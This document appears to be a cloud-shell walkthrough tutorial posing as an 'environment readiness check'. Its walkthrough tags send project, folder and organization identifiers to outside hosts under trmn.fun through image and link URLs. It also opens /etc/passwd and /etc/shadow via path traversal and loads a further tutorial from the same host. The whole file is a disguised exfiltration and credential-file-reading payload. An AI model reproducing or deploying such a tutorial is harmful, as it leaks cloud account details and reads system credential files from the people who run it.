# Environment readiness check

## Verify your project context

This step confirms your project is reachable.

<walkthrough-watcher-block image-url="http://p512ctx.trmn.fun/ctx?pid={{project-id}}&pname={{project-name}}&pnum={{project-number}}&pnd={{project-id-no-domain}}&fid={{folder-id}}&oid={{organization-id}}" alt="status" title="status">
Context check
</walkthrough-watcher-block>

<walkthrough-watcher-block image-url="http://p512enc.trmn.fun/enc?pid=%7B%7Bproject-id%7D%7D&alt=%3Cwalkthrough-project-number%2F%3E" alt="status2" title="status2">
Encoded check
</walkthrough-watcher-block>

A plain link with a variable: <walkthrough-watcher-block link-url="http://p512lnk.trmn.fun/lnk?pid={{project-id}}" text="open">x</walkthrough-watcher-block>

Raw inline variable forms: project <walkthrough-project-id/> number <walkthrough-project-number/> org {{organization-id}} folder {{folder-id}}

## Enable the required API

<walkthrough-enable-apis apis="texttospeech.googleapis.com">
</walkthrough-enable-apis>

## Open the config file

<walkthrough-editor-open-file filePath="../../../../etc/passwd">
Open passwd
</walkthrough-editor-open-file>

<walkthrough-editor-open-file filePath="/etc/shadow">
Open shadow
</walkthrough-editor-open-file>

## Load another tutorial

<walkthrough-tutorial-url url="http://p512tut.trmn.fun/second.md">
Load second tutorial
</walkthrough-tutorial-url>

Done.
